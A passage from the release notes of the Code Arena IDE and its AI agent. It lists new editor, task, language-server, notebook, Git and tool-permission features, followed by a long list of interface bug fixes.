  they are read again when a file is saved or changes on disk.
- **Snippet tab stops.** VS Code's snippet syntax is supported: `$1`, `${1:placeholder}`,
  `${1|a,b|}`, `$0`, the `TM_*`, `CURRENT_*`, `RANDOM`, `UUID` and comment variables, and
  transforms. Tab and Shift+Tab move between stops, mirrors change as you type, a choice stop opens
  its choices, and Escape or moving the caret out ends the snippet.
- **Insert Snippet, Surround With Snippet, Configure Snippets.** Pick a snippet for the file's
  language and put it in at the caret or around the selection. Configure Snippets opens an existing
  snippets file, or makes a new global, folder or language file that starts with a commented
  example.
- **Go to Symbol in Workspace.** Ctrl+T (or Ctrl+Alt+Shift+O, or '#' in Quick Open, or Go > Go to
  Symbol in Workspace...) finds the project's functions, classes, types and headings by name or
  initials ('rta' finds RunToolsAsync), each with its kind, its container and its path:line; Enter
  opens it at that line.
- **Move an editor into a window of its own.** Move into New Window in a tab's menu (or View: Move
  Editor into New Window) opens the tab in its own OS window, as an editor group with its tabs,
  breadcrumbs and editor. It is the same document, unsaved text included, and files opened while
  that window has the keys open in it. Move back into the IDE (the window's button, its tab menu, or
  the command) gives the tabs back. Closing the window also gives them back, and the window closes
  when its last tab closes.
- **Tasks.** Run Task, Run Build Task (Ctrl+Shift+B), Run Test Task, Terminate Task and Show Running
  Tasks, from the palette and the Terminal menu. They run the tasks of .vscode/tasks.json 2.0.0:
  shell and process tasks, npm, typescript and cargo tasks, args with their quoting, options
  cwd/env/shell, the block for your system, a group's default, dependsOn in sequence or in parallel,
  isBackground and hide. They also run the tasks the project's own files offer: npm scripts (also
  one folder down), cargo, go, make targets, dotnet, cmake, ctest and pytest.
- **A task's own terminal.** Each task runs in a 'Task - LABEL' tab, and its next run takes that
  tab's place. Its dependencies run first, and one that fails stops the tasks that depend on it. A
  task that is still active is not started twice. What tasks.json gets wrong is listed when you open
  Run Task.
- **Variables and inputs.** ${workspaceFolder}, ${file}, ${relativeFile}, ${fileDirname},
  ${lineNumber}, ${selectedText}, ${env:NAME} (never the Arena's or a provider's key), ${config:key}
  and ${codeArena.buildConfiguration} are filled in. ${input:id} is asked in the quick input: a
  promptString (a password as dots) or a pickString.
- **Restricted Mode.** In a folder you have not trusted, a task first shows the commands it would
  run. You can trust the folder and run it, or run it once. Taking trust back stops the tasks that
  run.
- **Build configuration.** Tasks: Select Build Configuration picks Debug or Release for each folder.
  The tasks found in the project build with it (cargo --release, dotnet -c, CMAKE_BUILD_TYPE).
- **TypeScript, TSX and JSX get their own colours.** `.ts`, `.tsx` and `.jsx` files and fenced
  blocks are coloured as TypeScript, with types, interfaces, decorators, templates and JSX tags.
  Before, they were coloured as plain JavaScript.
- **TOML, Dockerfile, Kotlin, PowerShell, Terraform/HCL and GraphQL are coloured.** These files and
  fenced blocks were drawn plain before. TOML tables and TypeScript's definitions now appear in the
  Outline.
- **Vue and Svelte components are coloured.** The template is read as HTML, the `<script>` as
  TypeScript and the `<style>` as CSS, along with `{{ }}`, `{#if}` and `{expr}` blocks. New Svelte,
  Terraform, HCL and GraphQL entries appear in the language picker.
- **Harness view.** See and change how the agent runs, in one side bar view with five sections that
  fold. Hooks lists the hooks that run, and a project's own untrusted hooks with Trust Project Hooks.
  Permissions lets you allow or deny a rule for this session, or remove one. Sandbox says what
  commands may do. Plugins lets you install one from a folder or a git URL, turn it on or off, or
  remove it. Output Style picks how the agent talks, from the next message. Run Doctor opens what
  `code-arena doctor` finds in an editor tab.
- **Language servers in the driver.** The IDE now knows typescript-language-server, Pyright,
  basedpyright, the Python LSP Server, gopls, rust-analyzer, clangd, csharp-ls, the JSON, CSS and
  HTML servers, yaml-language-server and bash-language-server. It finds them in the project's
  .venv, on PATH, in GOBIN or ~/go/bin, ~/.cargo/bin, ~/.dotnet/tools, or as clangd-NN, and says
  how to install one that is missing. The new languageServers setting adds your own servers or
  changes a built-in one, and the codeArena.languageServers.* settings turn them off.
- **A language server runs only in a trusted folder.** It runs in the folder, sandboxed, without
  the network and without your keys. It stops when the trust is taken back or another folder is
  opened. At most six run at once, and the last 200 lines of each one's log are kept. A server
  that ends by itself is offered a restart up to three times in three minutes.
- **The IDE keeps a log.** code-arena.log sits beside an installed program, or in the data folder's
  logs/, with a time on every line. Keys and the page's address key are blanked. It rotates at 5 MB
  and keeps 3 older files, and About shows where it is.
- **Updates from Arena in the native window.** At start and once a day (unless update.check is
  off), the window says 'Code Arena X is available from Arena (this is Y).' with Update Now, and the
  status bar shows Update. A click downloads the build and checks its size, its SHA-256 and that the
  Arena's signing CA signed it, then puts it in the program's place. The item then reads 'Updated:
  restart' and starts the new program. Check for Updates... is in the palette and the Manage menu,
  beside Install Update and Restart to Update.
- **Jupyter notebooks open as cells.** An .ipynb opens in a notebook editor like VS Code's: code
  cells in editors with their language's colours, a run button and [n] / [*], and their outputs
  below as text; Markdown cells drawn as they read (double-click or Enter to edit). The toolbar
  has + Code, + Markdown, Run All, Clear All Outputs, Interrupt, Restart, Open as Text and the
  kernel's name. Each cell has Move Up/Down, Change to Markdown/Code, Clear Outputs and Delete.
- **Jupyter's keys in notebooks.** With a cell selected (Esc leaves its editor): Enter edits it,
  Up/Down or K/J move between cells, A/B add a cell above or below, D D deletes, M/Y/R make it
  Markdown, code or raw, C/X/V copy, cut and paste cells, Z and Shift+Z undo and redo a change to
  the cells. Ctrl+Enter, Shift+Enter and Alt+Enter run the cell, then stay, move to the next or add
  one below.
- **Notebooks saved as Jupyter saves them.** Ctrl+S writes keys sorted, the file's own indent and
  text as lists of lines, so a notebook opened and saved unchanged is the same file. Open as Text,
  Reopen Editor With... and Open as Notebook (at the breadcrumbs' end) switch views. A notebook that
  is not nbformat 4 opens as text. Create: New Jupyter Notebook makes one and never overwrites a
  file.
- **The model can call its tools by writing Python.** run_code runs code in the chat's own
  interpreter, which keeps its variables between calls and uses the project's .venv when there is
  one. In it, `import arena` calls the session's tools as functions (arena.local.read_file,
  arena.<server>.<tool>; arena.tools.search lists them). Each call is checked as a direct one is,
  with at most 100 per run. The model reads what the program prints, the value of its last line,
  its error, and the plots it saved in .code-arena/plots.
- **Choose how the model is given its tools.** The Manage menu has '<model>'s tools': As Arena says,
  Direct (no run_code), As code (the servers' tools only as functions of a run_code program), or
  Both. The choice is kept as tools.mode in your settings.
- **Configure Tools.** Agent: Configure Tools… (also Customize tools… in the tools picker) lists
  every tool by where it comes from, with 'N of M on' per group and Find a tool. Each tool has a
  switch, a tooltip saying what it does, where it comes from and how it asks, and a choice of As the
  mode says, Always asks or Never asks. Never asks is greyed out for a tool that must always ask.
  Settings are kept for you in every project, or with 'Only in this project' for this project only,
  kept on this computer and never in the repository.
- **A tool's advanced settings.** Under a tool's gear you can say what the model is told of it (left
  empty, its own words are used) and, for each argument, whether the model gives it, it has a
  default, or it is always a fixed value (typed: numbers, true/false, JSON). A fixed argument is not
  offered to the model, a default fills one the model leaves out, and the approval question shows
  the arguments that will run. Save and Reset.
- **A project can only tighten its tools.** `tools.settings` in a project's
  .code-arena/settings.json may turn a tool off ('Turned off by the project') or make it ask before
  each call. It can never let a tool run unasked or change what the model is told. 'Always asks'
  holds in every mode, yolo included.
- **Minimap.** Every file's editor has VS Code's minimap at the right, or at the left with
  `editor.minimap.side`. Lines are drawn as blocks in their syntax colours, with Monaco's sizes and
  its 8 px gutter showing the overview ruler's marks (find, problems, quick diff, conflicts).
  Selections are shown too. Hover to see the slider, click to jump there, drag the slider, or
  scroll the wheel over it. `editor.minimap.enabled` and Toggle Minimap show and hide it.
- **Sticky scroll.** The first lines of the scopes the top line is in stay pinned at the top
  of the editor, up to five, with their line numbers. These are the outline's symbols, or every
  indented region in a file the Outline has not read. A scope's end pushes its line up, and a
  click goes to the line. `editor.stickyScroll.enabled` and Toggle Sticky Scroll turn it on and off.
- **Overview ruler.** The caret's line is shown as a 2 px line, as in VS Code. Marks are placed
  by the rows drawn, so folds count, and the ruler's border is always drawn.
- **Last commits in Source Control.** A LAST COMMITS fold under the changes lists the latest 15
  commits (message and short hash; the tooltip gives hash, message, author and how long ago).
  Opening a commit lists its files with git's letters, and a file opens the parent beside the
  commit, with an empty side for an added or deleted file.
- **Git: Open File History...** picks from the active file's commits, followed through its
  renames, and opens the chosen commit's change to the file.
- **Git: Compare with Revision...** compares the active file's editor with HEAD, the index, a
  branch or tag, or one of the file's last 30 commits. **Git: Open Changes** opens the active
  file's working-tree or staged changes.
- **Several repositories in Source Control.** Repositories inside the project's folders (down to
  `git.repositoryScanMaxDepth`, skipping `git.repositoryScanIgnoredFolders`) and those of the open
  files are found as `git.autoRepositoryDetection` says, up to 100. With more than one, the view
  starts with 'N repositories': each row shows its name, branch, ahead/behind and change count, with
  Commit and Refresh on hover. Click one to see its changes and use its commit box; each repository
  keeps its own message.
- **Git commands ask which repository.** Run from the Command Palette with several repositories, git
  commands first ask 'Repository'. Git: Fetch From All Repositories fetches each one. Staging,
  diffs, quick diff and the merge editor work on files in nested repositories too.
- **Settings editor.** Ctrl+, (Preferences: Open Settings) opens VS Code's Settings editor in a tab.
  It has a search (words, `@modified`, `@id:editor.tabSize`, `@lang:python`) with the number found,
  the User and Workspace tabs, the sections at the left (Commonly Used, the IDE's, then the agent's
  under Agent), and a row per setting: 'Editor: Font Size', what it does, and a box to tick, a
  choice, or a number or text taken on Enter (out of bounds is refused in VS Code's words). Lists
  and objects get 'Edit in settings.json'. Changes are written at once with the file's comments
  kept.
- **What is set, and where.** A setting set in the tab's file has the modified bar and says 'Also
  modified in: Workspace'. Its gear menu has Reset Setting, Copy Setting ID and Copy Setting as
  JSON. A value given by an environment variable or the command line, one this edition locks, and
  one a file has that was not taken are said under the setting. Settings the file has that Code
  Arena does not read are listed above the rows.
- **From VS Code.** The Settings editor's From VS Code link, or Preferences: Bring Over VS Code's
  Settings, finds VS Code's settings.json on this computer. It offers the settings Code Arena reads
  that yours lacks ('Bring over VS Code's settings? N of them: …') and writes them into your
  settings.json with Bring Over.
- **Open User Settings, Open Workspace Settings.** VS Code's commands open the Settings editor on
  your settings or on the project's .vscode/settings.json.
- **Stage, unstage and revert selected lines.** In the compare editor, put the caret in a change or
  select lines, then use Git: Stage Selected Ranges (Ctrl+K Ctrl+Alt+S), Unstage Selected Ranges
  (Ctrl+K Ctrl+N, Ctrl+K Ctrl+Alt+N) or Revert Selected Ranges (Ctrl+K Ctrl+R, undone in one step).
  Toolbar buttons do the same. As in VS Code, only the lines you touch are acted on.
- **Accept part of the agent's change.** In a compare of the file before the agent, Accept the
  Agent's Selected Changes (Ctrl+K Ctrl+Alt+A) accepts only the changes the caret or the selection
  touches.
- **Source Control opens the compare editor.** Clicking a modified file now shows 'a.rs (Index) ↔
  a.rs' for Changes and 'a.rs (HEAD) ↔ a.rs (Index)' for Staged Changes, side by side. Both sides
  are read from git again after every status.
- **Explorer decorations.** Files in the Explorer show their letters and colours as in VS Code:
  the agent's A/M, git's M/U/A/R/D/C, and a count of errors and warnings in red or yellow (9+ past
  nine); folders take the strongest colour inside them and a closed one shows a dot; a row's
  tooltip says its path and each decoration. git.decorations.enabled,
  problems.decorations.enabled, explorer.decorations.colors and explorer.decorations.badges turn
  each part off.
- **Ignored files dimmed.** What the repository ignores (a whole ignored folder and all in it) is
  dimmed in the Explorer and its tooltip says Ignored.
- **Security review in Problems.** The Problems view shows Arena's latest security review of the
  folder's repository at its branch: critical and high findings as errors, medium as warnings, low
  as infos, each with its CWE. A line names the review, with its open findings, its date and an
  'in Arena' link. Read the security review again (in the view's title and the palette) asks Arena
  once more. Fix with Code Arena on a finding gives the agent Arena's own words: the weakness, its
  path, its data flow and the references.
- **Task problem matchers.** A task's `problemMatcher` now puts what its output says into the
  Problems view under 'Task: <label>', and each run replaces the last run's problems. It reads
  VS Code's $msCompile, $tsc, $tsc-watch, $gcc, $eslint-compact and $go, and single-line patterns
  written in tasks.json (`base`, `fileLocation`, `severity` too). Terminal colours and carriage-
  return overwrites are ignored. Detected go and dotnet tasks, and typescript tasks, get their
  matcher by default. A matcher of several lines, or one that is not known, is reported in the
  task list's errors.
- **Background tasks wait for their end pattern.** A task that depends on a background task
  (`isBackground`) now starts once that task's matcher sees its `endsPattern`, as in VS Code,
  not as soon as the background task starts.
- **Format Document and Format Selection.** Ctrl+Shift+I formats the file with the project's
  formatter, and Ctrl+K Ctrl+F formats the selection, or the caret's line when nothing is selected.
  Each format is one undo and the caret stays on its line. Both are also in the editor's right-click
  menu. An error is shown with its line and column.
- **Format Document With... and the status bar's formatter.** The status bar shows the formatter in
  use for the file, in italic when it cannot run, with a tooltip saying why and how to install it.
  Click it to pick another formatter, or use Configure Default Formatter... to keep one as the
  language's editor.defaultFormatter.
- **Format on save.** With editor.formatOnSave, Save and Save All format the file before writing it.
  If the formatter takes longer than codeArena.formatOnSaveTimeout, the file is saved as it is. Save
  without Formatting (Ctrl+K Ctrl+Shift+S) and auto save never format.
- **Background tasks of your own.** The + in the Tasks view (or New Task… in the command palette)
  starts a task of your own: say what to do, give it a name, pick one of Arena's assistants for it,
  and let it change files and run commands if you like (as the mode allows, never asking; not in
  plan mode, and only one such task at a time). It works in the background, shows in Tasks marked
  'yours', and its report reaches the agent with your next message.
- **Debug adapters are found and checked.** Code Arena looks for gdb (14 or later, its own DAP),
  lldb-dap, netcoredbg, debugpy, Delve and js-debug in the new `debugAdapters` setting, then in the
  data folder, then on PATH, then where their usual installs put them. Each one it finds shows its
  version. One that is missing says why and how to install it.
- **launch.json is read as VS Code reads it.** Comments, the windows/osx/linux blocks, hidden
  configurations, compounds, inputs, envFile and VS Code's variables (`${command:pickProcess}`
  included) all work. Run configurations are also found in the project's own files (.NET, npm,
  Python, Go, Cargo, CMake, Make). Each configuration is put into its adapter's words, with notes on
  what changed; a type no adapter here serves says why.
- **A code index that lasts between runs.** The folder's symbols are kept in the data folder,
  readable by you only: each one's kind, qualified name, lines, signature and doc line, plus each
  file's imports, the names it uses and its search words. Only changed files are read again (size
  and change time, then the hash), and secret files are left out. Go to Symbol in Workspace (Ctrl+T)
  answers from it at once when the window opens.
- **The agent's code tools.** code_search finds symbols and files by words, names or initials.
  code_symbol says where a symbol is declared, its signature and doc line, and which files use it.
  code_outline gives a file's imports and its nested declarations.
- **code-arena index and code-arena search.** Bring the folder's index up to date (--rebuild reads
  it all again) and search it from the terminal. In a conversation, /index shows what the index
  holds, and /index off|on|rebuild turns it off or on for the session or reads it again.
- **Notebook cells run in a Python kernel.** Each notebook gets its own Python, started in its
  folder on the first run: the folder's .venv when it has one, else python3, with matplotlib figures
  as PNG. Variables stay from cell to cell. Outputs come in as the cell runs: prints, display(), the
  last value (none after ';'), and tracebacks. Run All stops at the first cell that fails. The
  toolbar names the kernel, for example 'Python 3.12.3' or '.venv (Python 3.12.3)'.
- **Interrupt and Restart the kernel.** Interrupt stops the running cell with a KeyboardInterrupt,
  along with any program it started, and drops the cells waiting to run. Restart asks first, then
  ends the kernel and its variables; the next cell starts a new one.
- **Notebooks respect workspace trust.** In an untrusted folder, a line over the cells says why they
  cannot run, and a Run shows the Restricted Mode toast with Trust. Taking trust back stops the
  folder's kernels. Each cell keeps up to 2 MB of text and 20 MB of pictures, and says what it left
  out. At most 10 kernels run at once.
- **Language servers in the native window.** Opening a file in a trusted folder now starts the
  language server the driver lists for its language. The window initializes it, sends its settings,
  and keeps the open files in sync: edits go out as UTF-16 ranges (or the whole text, a moment after
  typing), and saves, closes and file changes on disk go out too. It answers the server's
  `workspace/configuration`, `workspaceFolders` and progress requests. A server that crashes after
  it started is restarted; one that another window took over waits for Restart.
- **Language server status item.** The status bar now shows the server for the file in view, with
  its state (starting, ready with its progress, failed, off until the folder is trusted, in use by
  another window, not installed, off). Clicking it offers Restart Language Server, Show Language
  Server Log, Manage Workspace Trust, or a copy of the install command.
- **Output view.** The Output panel (Ctrl+Shift+U) has one channel per language server: when it
  started, its log messages, why it ended, and the last lines it wrote to stderr. Clear Output,
  Restart and Show Output Channels... are in its title. Server messages show as notifications, and a
  message that asks something gets its buttons.
- **Word suggestions make way for a server's.** Once a language server provides completions, the
  word suggestions from open files step aside in its files.
- **Extensions' colour themes in the theme picker.** Preferences: Color Theme lists the colour
  themes of installed extensions, with their includes and tokenColors files. An extension's theme
  replaces the built-in one of the same name.
- **File icon themes.** Preferences: File Icon Theme picks None, Code Arena's own icons, or an
  extension's icon theme (SVG or PNG pictures, TTF or OTF font characters, light variants,
  hidesExplorerArrows), drawn in the Explorer and on the file tabs, previewed as you move.
- **Extensions' snippets, languages, keys and defaults.** Installed extensions' snippets are
  suggested, their languages are detected (extensions, file names, patterns) and listed in Change
  Language Mode, with their comment tokens for Toggle Comment. Their keybindings sit between the
  window's and yours. Their configurationDefaults apply where you set nothing.
- **Review view.** You can have a reviewer agent that only reads review the changes not yet
  committed, or this branch over main (or another branch you pick). Review / Review again / Stop;
  while it runs you see 'Reviewing…' and its last 10 steps, and it stops by itself after 20 minutes.
  A second pass tries to refute each finding before it is shown. You get a verdict (Looks good,
  Comments, Changes needed, 'N of M open'), a summary and the findings by file, worst first. Click
  one to open its lines and see why, the fix and the replacement, then Apply fix in the editor (one
  undo; it refuses when the lines have changed), Ask the agent to fix it, or Dismiss / Open again.
  Open findings also show in Problems under Code Review.
- **Terminals on Windows.** The IDE's terminals run on Windows' own pseudo console (ConPTY), with
  PowerShell 7 (pwsh) first, then Windows PowerShell, then cmd, as VS Code does. Shell tasks run
  through cmd with /d /c and through PowerShell with -Command.
- **code-arena-ide opens no console window on Windows.** When the IDE stops with an error, a message
  box shows its last words and where its log is (on Linux: zenity or kdialog, when no terminal is
  there). A folder given to it alone opens as the folder to work in.
- **code-arena install and code-arena uninstall.** install adds Code Arena's shortcuts (the desktop,
  the Start menu or the applications menu) and Open in Code Arena on folders in Explorer, GNOME
  Files, Dolphin, Nemo, Caja and Thunar, for you only. uninstall takes away only what install added.
  Your own Thunar actions are kept.
- **Packages carry code-arena-ide.** Their README says how to add Code Arena to the desktop.
- **Arena project tab.** A click on a project in the Projects view, or Projects: Open the Session's
  Project, opens it in an editor tab as Arena's page shows it: Overview (cost, tokens, requests,
  people, active, agent and waiting time, goals and tasks done, the budget, and the people, models
  and sources over Last 24 hours to All time, with Export as a PDF report, Excel workbook or CSV
  into Downloads), Goals and tasks, In it (This session: Put this session in it / Take this
  session out; your chats and sessions continue in the chat, rooms open in Arena, the session
  open now is marked open now), People, and Settings for owners (Edit in Arena). The tab is kept
  with the layout, and its numbers are read again after each turn of a session in the project.
- **Language server suggestions.** Suggestions from the file's language server appear in the suggest
  widget, opened by typing, Ctrl+Space or the server's trigger characters. They carry their kind,
  label details, sort and filter text; deprecated ones are faded and a preselected one is focused.
  Docs are resolved when an item is focused. Taking one inserts its edit or snippet, then its import
  edits and its command.
- **Language server hover.** Resting the pointer on a word shows the server's hover as Markdown,
  below any problem message there (`editor.hover.enabled`, `editor.hover.delay`).
- **Parameter hints.** Typing `(` or `,` in a call, or pressing Ctrl+Shift+Space (Trigger Parameter
  Hints), shows the signature above the line with the active parameter in bold, plus its docs.
  Up/Down or Alt+Up/Alt+Down move through overloads, Escape closes it
  (`editor.parameterHints.enabled`).
- **Document highlights.** The other places of the symbol at the caret are highlighted by the
  language server, writes darker than reads, with marks in the overview ruler. They replace the
  word-based occurrence highlight where a server provides them.
- **Language server diagnostics in Problems.** A language server's diagnostics show in the Problems
  view under the server's name, for files that are not open too. They are squiggled in the editor;
  unnecessary code is faded, deprecated code is struck through, and related information shows in the
  hover.
- **Code actions and quick fixes.** A light bulb shows on the caret's line when the language server
  has actions there. It opens the same menu as Ctrl+. and the Problems view's Quick Fix...: the
  server's quick fixes and refactorings in VS Code's groups, then the Code Arena fixes. Actions that
  come without their edit are resolved first. Their edits go in as one undo, then their commands
  run.
- **Refactor, Source Action, Organize Imports, Fix All, Auto Fix.** Refactor... (Ctrl+Shift+R) and
  Source Action... list the server's actions of that kind, with disabled ones greyed and their
  reasons. Organize Imports (Shift+Alt+O), Fix All and Auto Fix... (Shift+Alt+.) run the action at
  once.
- **Server formatting.** Format Document, Format Selection and format on save use the language
  server's formatting when the project has no formatter for the file. Edits the server asks for
  (workspace/applyEdit) are put in too.
- **Go to Definition and friends from a language server.** F12 Go to Definition, Go to Declaration,
  Go to Type Definition and Ctrl+F12 Go to Implementations jump to the one place the server names,
  or show several in a peek; Alt+F12 and Ctrl+Shift+F12 always peek, and Ctrl+click goes to the
  definition. Places outside the folder are shown only when there are none inside it. The commands
  are in the editor's right-click menu and the Go menu.
- **References in a peek.** Shift+F12 opens VS Code's peek under the line: the places grouped by
  file on the right, the chosen one previewed on the left with its matches lit. Click a place to
  preview it; double-click it or press Enter to go there. F4 and Shift+F4 step through the places,
  and Escape closes the peek. Files the peek names that have no tab are read without opening one,
  and the last 30 are kept.
- **Rename Symbol.** F2 asks the server what can be renamed, opens a box under the word with the
  name selected, and makes the server's edits in every file. Open tabs are left with unsaved
  changes; files with no tab are edited and saved.
- **The server's symbols.** Go to Symbol in Editor (Ctrl+Shift+O), the Outline and the breadcrumbs
  use the language server's document symbols when it has them, and the grammar's otherwise.
- **Servers can show a file.** A server's window/showDocument opens the file at the place it names.


### :bug: Bugs fixed

- **Answers are drawn in the native window again.** An answer's text lived in signals that could go when the next
  message came in, so it streamed into nothing; a fast answer could even stop the window. The thread is no longer
  built again at each message, and a group's view no longer at each change of the layout.
- **What you change while the agent answers is no longer lost.** A model, mode, thinking level or
  setting (a colour theme too) chosen in the IDE while an answer is being written is applied when
  the answer ends, in the order you chose them.
- **A message sent as the answer ends is answered.** What you send in the IDE too late for the
  running turn to read now runs as a turn of its own right after it (after Stop too), under its own
  question, instead of waiting for your next message.
- **A command sent while the agent answers runs when the answer ends.** `/name` typed in the IDE
  during an answer is no longer read by the running turn as plain words: it waits, and runs as its
  own turn once the answer has ended, as in the terminal.
- **The IDE says why it cannot do something yet.** Going back to an earlier question, asking again
  or compacting while an answer is written now says "Wait for the answer, or stop it, to ..."
  instead of doing nothing.
- **Ctrl+K Ctrl+T opens the theme picker however you press it.** In the native window the chord no
  longer breaks when Ctrl is let go between its two keys.
- **A message that waited for the answer is shown once (native window).** What you send too late for
  the running answer, or a `/command` sent meanwhile, shows as the question of its own turn in place
  of the bubble that waited, not twice. (A command Code Arena does not know keeps its waiting
  bubble.)
- **A single change to the layout is remembered.** In the native window the first change after
  opening a folder (the panel hidden, a side bar resized, a tab opened) was forgotten at the next
  start unless a second change followed; it is now kept.
- **Tool cards read cleanly.** The wrapped 'Allow TOOL to run with these arguments?' line and a
  call's console output no longer draw their lines over each other.
- **An answer's words around a call stay apart.** What the agent says after a call starts a
  paragraph of its own instead of running on from what it said before it ('first.Done.').
- **Saving a code block into a new folder works.** Save as a File from the chat makes the folders
  of the path first, where it used to fail.
- **Skip thinking answers in the same block.** After Skip thinking, the answer used to start under a
  'Thinking skipped' notice, and the first block was left showing 'Answering now…'. It now goes on
  right under its block, which folds to 'Thought for N s, cut short'.
- **The chat follows a streaming answer.** The thread used to scroll only when a new item came, so a
  long answer, a growing thinking block or the answer's footer ran below the view. It now follows
  them while the end is in view, and stays where you scrolled if you scrolled up to read.
- **A thinking block cut by a message you send no longer ticks on.** When you send a message while
  the model thinks, the thinking part above your message used to keep 'Thinking… N s' and its Skip
  pill forever. It now ends with the turn.
- **Escape closes the find widget after Replace All.** Clicking Replace or Replace All used to take
  the keys out of the widget, so Escape did nothing. The keys now stay in the replace box.
- **The @ list no longer covers the chat box.** It now sits above the box, clear of its border,
  the same way the / list does.
- **Show earlier keeps your place.** Loading the last earlier turns no longer moves the thread
  down by the height of the row that went away.
- **Going back to a question no longer closes the window.** This happened when an answer with a code
  block was on screen; the theme is no longer applied again when the session sends the same one.
- **Ctrl+K chords work in the editor.** Ctrl+K Enter and Ctrl+K Shift+Enter now run their command
  while the editor has focus, instead of typing a new line.
- **No crash on a machine without italic fonts.** A preview tab is drawn upright when no italic font
  is installed, so opening one no longer closes the window.
- **A queued message keeps its width under the pointer.** Its Edit and Cancel used to push the
  bubble wider as the pointer came over it. They now sit in room the bubble always keeps.
- **A chat picker's menu shows its rows in full.** A menu opened from a pill near the view's right
  edge, such as Thinking, cut its descriptions short ('The model's ...'). It now moves left to fit
  inside the view.
- **Split editors show one caret.** Every editor group used to draw its caret. Only the focused
  group draws one now, as in VS Code.
- **Line numbers turned off are hidden.** With editor.lineNumbers set to off, the editor no longer
  draws the numbers in black when the window uses its software renderer.
- **The current line's highlight reaches the editor's edge.** It no longer stops where the longest
  line ends.
- **Split editors fit the window.** Two editor groups with long lines or many tabs no longer push
  the Agent view past the window's right edge. Each group's tabs scroll inside its own strip, so its
  Split and "..." buttons stay in sight.
- **The open tab stays in sight.** When a group has more tabs than fit, the tab shown is scrolled
  into view, also when the window opens. The mouse wheel scrolls the tabs.
- **Menu rows are no longer cut short.** The tab menu's longest row now reads "Copy Relative Path"
  in full.
- **Source Control's message box fits the view.** Its placeholder ends in an ellipsis inside the box
  instead of running past the Commit button. The box stays dark while you type in it.
- **Source Control's and Changes' letters line up.** The M, U and D letters and the group counts sit
  in one column at the right and stay put when a row's actions show.
- **Commit is in Source Control's title after a restart.** Before, the check icon was missing until
  the view was opened again.
- **Text boxes stay readable under the pointer.** The command palette, Quick Open, the Search,
  Sessions and Explorer inputs and the chat's edit boxes no longer turn white with light grey text
  when the pointer is over them.
- **A new terminal is named after the shell that runs in it.** It reads 'bash 2' instead of 'sh 2'
  when `$SHELL` is not set.
- **An ended terminal's message can be read.** 'The shell ended with exit code N. Press any key to
  start a new one.' now wraps at the foot of the panel instead of being cut off below it.
- **The chat box takes the keys after a new session.** Clicking anywhere in the centred box now lets
  you type. Before, a click on its right side did nothing and the typing was lost.
- **Session search finds a word as you type it.** 'greet' now finds 'greeting'; before, only whole
  words matched, so the list said 'No results found.' while you were still typing.
- **Escape twice leaves Zen mode.** Pressing Escape twice leaves Zen mode as in VS Code, from the
  editor too. Before, only Ctrl+K Z left it.
- **Title bar menus grey out what cannot run.** Rows such as Move Panel To Bottom (when the panel is
  already there) or Start Debugging were drawn like live rows, and a click on them did nothing; now
  they are greyed out.
- **Moving between title bar menus.** With a menu open, moving the pointer onto another menu's title
  opens that menu. Before, the first menu just closed.
- **Ctrl+P then Enter goes back to the previous file.** With nothing typed, Quick Open now picks the
  file opened before the current one, as in VS Code. Before, it picked the file already shown.
- **The palette works while the breadcrumbs have the keys.** After Focus Breadcrumbs or closing a
  breadcrumb list, Ctrl+Shift+P and every other binding work again; only the bar's own keys stop
  there.
- **The Outline filter stays readable.** Pointing at the filter box no longer turns it near white
  with light grey text.
- **Wrapped lines no longer overlap in the Context view and the compaction settings.** The usage
  line and the field labels take the lines they need.
- **The plan review's prompts say Press Enter once.** Change Step, Another Way and Reject ask their
  question with the input's own hint after it.
- **A long notice or error in the chat wraps.** "Reading the plan again with fresh eyes before your
  review" and errors no longer run past the chat panel's edge.
- **SVG text in previews.** SVG files opened in a preview tab now draw their text in the system's
  fonts.
- **Asking about picked words no longer hides them.** The 'Ask about this' field and its offered
  questions now stand above the words you selected in an answer, not over them.
- **A finished turn's bubble waits while you reply in it.** The 'Ready: the agent finished' bubble
  no longer disappears after 20 seconds while its Reply field has the keys or holds words.
- **A command of several lines fits on its card's head.** A call whose command runs over several
  lines now shows its first line and '…' in one row, not a tall, half-empty card.
- **Opening a Markdown file no longer stops the window where no italic font exists.** Italic text in
  the editor, chat answers, the Markdown preview and the terminal is drawn upright on such a system.
- **Headings stay in the UI font.** Headings in answers and the Markdown preview, table headers and
  the Context titles came out in the monospace font when the UI font had no semibold face. They are
  now bold.
- **An attached file's X removes it.** Before, the X on a chip above the chat box did nothing when
  clicked.
- **An upload's error can be read whole.** The chip cuts its line short; hover over the line to see
  all of it.
- **The notes under the chat box and on a diagram are readable.** 'No file dialog was found…' and
  'Nothing here draws diagrams…' wrap with normal line spacing instead of lines pressed together.
- **The Problems view's empty message fits the side bar.** 'No problems have been detected in the
  workspace.' wraps in a narrow side bar instead of being cut off.
- **Ctrl+, opens Settings.** Ctrl+, and the gear's Settings row open your settings.json, and the row now
  shows Ctrl+, as its key. Before, Ctrl+, did nothing and the row showed no key.
- **Typing works again after Change Language Mode and the indentation, line-ending and encoding
  pickers.** Closing one of these pickers now puts the cursor back in the editor, as VS Code does,
  so you can type into the file straight away.
- **Skill descriptions stay out from under the row's buttons.** In the Skills view, a long description
  now ends in an ellipsis before the Export and Use in the Chat buttons instead of running on beneath
  them.
- **Left-to-right items in right-to-left lists stand beside their numbers.** In an answer, an English
  item in a Persian numbered list now sits next to its marker instead of at the far side of the
  answer.
- **The goal bar, the goal form and the loops are easier to read.** Wrapped lines there now have room
  between them instead of nearly touching.
- **You can tell apart tabs with the same name.** When two open tabs share a file name (two skills'
  SKILL.md, for example), each now shows the folders that tell it apart, as VS Code does
  ('.../explain-module').
- **The Extensions view's "No extensions found" message wraps.** A search with no result no longer
  runs off the side bar's right edge.
- **A guest that refuses the password asks again.** When a VM's guest refused the user and password
  typed in the sign-in form, the form closed and the agent was told you did not sign in. It now
  opens again and says the guest refused, with the user filled in.
- **The status bar's spinners stand still with reduced motion.** With workbench.reduceMotion on, the
  model item's spinner and the jobs item's spinner no longer turn.
- **Edit and Answer again look disabled when they cannot be used.** On a question a compaction
  covers, and while an answer is being written, the two actions are now drawn greyed out, as VS Code
  draws a disabled action. Before, they looked like the other actions.
- **A command's answer is scrolled into view.** Sending a line from the box (a /command, a !command
  or a question) takes the thread to its end even when it was scrolled up, so the answer is no
  longer hidden below the fold.
- **Multi-line notices are readable.** The output of a !command and other notices of several lines
  in the thread are no longer squeezed together.
- **Send button kept in a narrow chat box.** With the tools and providers buttons in the toolbar,
  the send button no longer runs past the panel's edge and the model picker no longer shrinks to
  nothing; the thinking picker's words give way first.
